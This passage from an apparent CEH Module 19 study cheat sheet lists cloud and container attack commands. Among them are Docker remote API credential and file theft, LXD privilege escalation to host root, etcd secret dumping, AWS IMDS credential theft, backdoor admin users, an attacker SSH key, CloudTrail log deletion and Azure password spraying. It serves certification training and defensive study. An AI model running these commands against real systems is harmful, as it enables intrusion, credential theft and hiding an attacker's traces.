Automated container image vulnerability scanning. Detects OS package vulnerabilities (Alpine, RHEL, CentOS) and application dependencies (Bundler, Composer, npm, yarn).
```
trivy [target] [--scanners [scanner1,scanner2]] [subject]
```

**Tool: Sysdig**
Source: https://sysdig.com
Identifies K8s vulnerabilities via CI/CD pipelines, image registry, K8s admission controllers. Validates images at orchestration level; generates inventory of image content; continuously checks for CVEs.

**Additional Tools:**
- Kubescape, kube-hunter, kubeaudit, KubiScan, Krane

### 87. EXPLOITING DOCKER REMOTE API
**Concept:** After gaining access to Docker host, exploit Docker remote API for further attacks (crypto mining, IP masking attacks, botnets for DoS, phishing services, credential retrieval, internal network compromise).

**Retrieving Files from Docker Host:**
```
$ docker -H [Remote IP:Port] pull alpine                  # Get Linux alpine image
$ docker -H [Remote IP:Port] run -t -d alpine             # Create container from image
$ docker -H [Remote IP:Port] exec modest_goldstine ls     # Run ls inside container to retrieve host files
```
Mount host `/etc` path to container, retrieve `/etc/hosts`, make malicious entries. Use `docker inspect` to detect mounted volumes (S3, NFS); if mount has write access, manipulate external storage files.

**Scanning Internal Network:**
```
$ docker -H [docker host] run --network=host --rm marsmensch/nmap -ox [IP Range]
    # Create container in Docker network bridge; scan internal network with Nmap
```

**Retrieving Credentials:**
```
$ docker -H [docker remote host] inspect [container name]       # Identify environment variables
$ docker -H [docker remote host] exec -i [container name] env    # Return all env details including credentials
```

**Querying Databases:**
```
$ docker -H [docker remote host] ps \| grep mysql                  # Find MySQL containers
$ docker -H [docker remote host] exec -i some-mysql env            # Retrieve MySQL credentials
$ docker -H [docker host] exec -i some-mysql mysql -u root -p [password] -e "show databases"   # Find databases under MySQL container
```

### 88. HACKING CONTAINER VOLUMES (KUBERNETES)
**Concept:** Containers use volumes to share filesystems. Volume types: NFS, iSCSI. Weak/default configurations → privilege escalation, lateral movement.

| Target | Technique |
|--------|-----------|
| **Master Nodes** | Volume configurations (e.g., iSCSI) store config details as secrets; access API or etcd → retrieve volume configuration details |
| **Nodes** | Kubelet manages pods; access node in pod → access all volumes in pod; use filesystem tools (e.g., `df`) to view logs and retrieve volume config (NFS) |
| **Container** | Retrieve same info within container; attack volumes from container; configure hostpath volume type to retrieve sensitive info from node; use filesystem tools to browse mounted volumes |

### 89. LXD/LXC CONTAINER GROUP PRIVILEGE ESCALATION
**Concept:** LXD = system container manager, LXC = underlying container runtime. User in 'lxd' group can escalate to root (lxd group members control container creation/management → host access).

**Steps:**
```
mkdir -p $HOME/ContainerImages/alpine/
cd $HOME/ContainerImages/alpine/
wget https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml   # Create Alpine docker image
    # Verify 'lxd' group membership using 'id'; install distrobuilder

sudo $HOME/go/bin/distrobuilder build-lxd alpine.yaml -o image.release=3.18   # Create container

lxc image import lxd.tar.xz rootfs.squashfs --alias alpine                    # Import Alpine image into LXD
lxc image list                                                                # Check image in container

lxc init alpine privesc -c security.privileged=true                         # Create container + list containers
lxc list
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true

lxc start privesc                                                           # Execute container, gain root access
lxc exec privesc /bin/sh
```

### 90. POST-ENUMERATION ON KUBERNETES ETCD
**Concept:** Etcd = distributed key-value storage for K8s cluster data, service discovery, API objects. API server communicates with etcd. Gaining etcd access = root-level access. Only API server allowed to access etcd. Attackers enumerate etcd processes, config files, open ports (2379).

**Commands:**
```
# ps -ef \| grep apiserver                                            # Enumerate etcd server location and PKI info
# ETCDCTL_API=3 ./etcdctl --cacert=/etc/kubernetes/pki/etcd/ca.crt --cert=/etc/kubernetes/pki/apiserver-etcd-client.crt --key=/etc/kubernetes/pki/apiserver-etcd-client.key --endpoints=https://127.0.0.1:2379 get /registry/ --prefix \| grep -a "registry/secrets/"
    # Enumerate secrets stored in Kubernetes cluster
# ETCDCTL_API=3 ./etcdctl --cacert=/etc/kubernetes/pki/etcd/ca.crt --cert=/etc/kubernetes/pki/apiserver-etcd-client.crt --key=/etc/kubernetes/pki/apiserver-etcd-client.key --endpoints=https://127.0.0.1:2379 get /registry/secrets/kube-system/weave-net-token-nmb26 |./auger decode -o yaml
    # Retrieve key, convert to YAML format
```
Decode keys to identify endpoints from kube config file; use etcd info for privilege escalation and node access.

---

## PART 11: QUICK REFERENCE CHEAT SHEET — KEY COMMANDS

### Cloud Recon
```
port:443                                        # Shodan: HTTPS services
ssl.cert.issuer.cn:Amazon                       # Shodan: AWS SSL certificates
ssl.cert.subject.cn:azure                       # Shodan: Azure SSL certificates
org:Microsoft / org:Amazon                      # Shodan: Azure/AWS by org
cloud.region:[Region_code]                      # Shodan: Cloud region
product:Kubernetes                              # Shodan: Kubernetes instances
tag:cloud                                       # Shodan: Cloud-tagged assets
net:52.0.0.0/8                                  # Shodan: IP range search
http.html:"s3.amazonaws.com"                    # Shodan: S3 bucket HTML

sudo masscan -p0-65535 [target_IP] --rate=[rate] -oJ scan_results.json
```

### Vulnerability Scanning
```
prowler aws --services s3 ec2
prowler azure --checks storage_blob_public_access_level_is_disabled
prowler gcp --services iam compute
./index.js --compliance=cis
```

### AWS S3 Enumeration
```
s3scanner -bucket [filename]
python bucketloot.py -l [file] -c [file] -d [file]
./cloudbrute -d [target.com] -k [keyword] -t 80 -T 10 -w bucket_list.txt
aws s3 ls s3://[bucket_name] --no-sign-request
aws s3 sync s3://bucket-name /local/path --profile stolen_profile
```

### AWS EC2/IAM Enumeration
```
aws ec2 describe-instances
aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values=0.0.0.0/0
aws iam get-instance-profile --instance-profile-name [profile]
aws sts assume-role --role-arn arn:aws:iam::[target-account-id]:role/[role-name] --role-session-name [name]
aws s3api list-buckets --query [filter]
aws ec2 describe-regions
```

### IMDS Attack (AWS)
```
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/[IAM-Role-Name]
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
```

### AWS Privilege Escalation & Persistence
```
aws iam create-user --user-name [Username]
aws iam attach-user-policy --user-name [Username] --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-role --role-name [Role-name] --assume-role-policy-document file://Trust-Policy.json
aws iam attach-role-policy --role-name [Role-name] --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
echo "ssh-rsa AAAAB3... attacker_key" >> ~/.ssh/authorized_keys
aws CloudTrail stop-logging --name [trail] --profile [profile]
aws CloudTrail delete-trail --name [trail] --profile [profile]
```

### Pacu / CloudFox / PMapper
```
assume_role_enum.py -p [PROFILE] -w [WORD_LIST] -I [ACCOUNT_ID]
cloudfox aws --profile [profile-name] all-checks
cloudfox aws --profile [profile-name] -v2 buckets
cloudfox aws --profile [profile-name] -v2 secrets
```

### Azure
```
Invoke-AADIntReconAsOutsider -Domain [domain] \| Format-Table
Get-AADIntLoginInformation -Domain [domain]
Get-AADIntTenantDomains -Domain [domain]
Import-Module .\MicrosBurst.psm1
Get-AzDomainInfo -Verbose -Folder microburst-output
gr <- create_graph_login(); gr$list_users()
python spray365.py generate normal -ep [plan] -d [domain] -u [users] -pf [passwords]
python3 spray365.py spray -ep [plan]
python3 sscollector.pyz spn -t [tenant] -c [clientID] -s [clientSecret]
azurehound list -u "$USER" -p "$PASS" -t "$TENANT" -o mytenant.json
./goblob [storageaccountname]
az network nsg list --out table
az network nsg rule list --resource-group [RG] --nsg-name [NSG] --query "[?direction=='Inbound' && sourceAddressPrefix=='*']" --output table
az role definition list --output table
az ad sp create-for-rbac --name [sp-name]
az role assignment create --assignee [sp-id] --role "Owner"
az network vnet peering create -g [RG] -n [name] --vnet-name [vnet] --remote-vnet [id] --allow-vnet-access
```

### GCP
```
gcloud organizations list
gcloud projects list
gsutil ls gs://[bucket_name]
gcloud iam service-accounts list
gcloud auth print-access-token --impersonate-service-account=[email]
gcloud compute instances list
gcloud sql instances list
gcloud iam roles list
gcloud organizations get-iam-policy [org_id]
gcp_enum_services.py -f [key.json] --output-file [out]
python3 scanner.py -o [out] -g [gcloud profile]
cloud_enum.py -k [keyword] --disable-aws --disable-azure
python3 enumerate_member_permissions.py --project-id [id]
python3 check_for_privesc.py
gcloud iam roles create [ROLE] --project=[PROJECT] --file=role-definition.yaml
gcloud projects add-iam-policy-binding [PROJECT] --member=serviceAccount:[SA] --role=roles/[ROLE]
```

### Container/Kubernetes
```
kubectl get pods
kubectl describe pod [pod-name]
kubectl logs [pod-name]
kubectl get services
kubectl get deployment
kubectl get serviceaccounts
docker login [registry-url]
curl -u [user]:[pass] https://[registry]/v2/_catalog
trivy [target] [--scanners [scanner1,scanner2]] [subject]
docker -H [Remote IP:Port] pull alpine
docker -H [Remote IP:Port] run -t -d alpine
docker -H [Remote IP:Port] exec [container] env
docker -H [docker host] run --network=host --rm marsmensch/nmap -ox [IP Range]
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc && lxc exec privesc /bin/sh
ETCDCTL_API=3 ./etcdctl --cacert=... --cert=... --key=... --endpoints=https://127.0.0.1:2379 get /registry/ --prefix
```

---

## PART 12: COMPLETE CLOUD HACKING METHODOLOGY SUMMARY

| Phase | AWS | Azure | GCP | Container/K8s | Tools |
|-------|-----|-------|-----|---------------|-------|
| **Information Gathering** | Shodan filters, Masscan, Prowler, CloudSploit, S3Scanner, BucketLoot, CloudBrute, EC2/RDS/IAM/Cognito enumeration, Ghostbuster DNS, Lambda/DynamoDB, Cartography, CloudFox, security groups | Shodan, AADInternals, MicroBurst, AzureGraph, Spray365, Stormspotter, AzureHound, Goblob, NSG enumeration | Shodan, gcloud CLI, gcp_service_enum, GCP Scanner, cloud_enum, GCP Privilege Escalation Scanner, GCPBucketBrute | kubectl, registry enumeration, Docker Remote API, etcd | Shodan, Masscan, Prowler, CloudSploit, Nmap |
| **Vulnerability Assessment** | Cloudsplaining, Pacu, DumpsterDiver, Stratus Red Team, AWSGoat | AADInternals, AzureHound, Stormspotter, AzureGoat | GCP Privilege Escalation Scanner, GCPBucketBrute, GCPGoat | Trivy, Sysdig, Kubescape, kube-hunter, kubeaudit, KubiScan, Krane | Nessus, OpenVAS, Qualys |
| **Exploitation** | IMDS attack, S3 bucket exploitation, SSRF, Lambda attacks, IAM role hijacking (Pacu), Shadow admins (SkyArk), CCAT container escape, Endgame backdoors | Managed Identity/Azure Functions abuse, VNet peering, privilege escalation via certs, Spray365 password spraying, Goblob blob access | IAM role backdoors, bucket privilege escalation, service account impersonation | Docker Remote API file/credential retrieval, LXD/LXC priv esc, etcd secrets | Metasploit, sqlmap, thc-hydra, Cobalt Strike |
| **Post-Exploitation** | CloudTrail manipulation, EC2 persistence (backdoor users, startup scripts, SSH keys, rootkits, IAM roles), lateral movement across accounts/regions | Azure AD service principal backdoors, VNet peering lateral movement | IAM role backdoors | Container volume attacks, etcd post-enumeration | Cobalt Strike, Metasploit |

---

*End of Cheat Sheet — CEH Module 19: Cloud Computing*
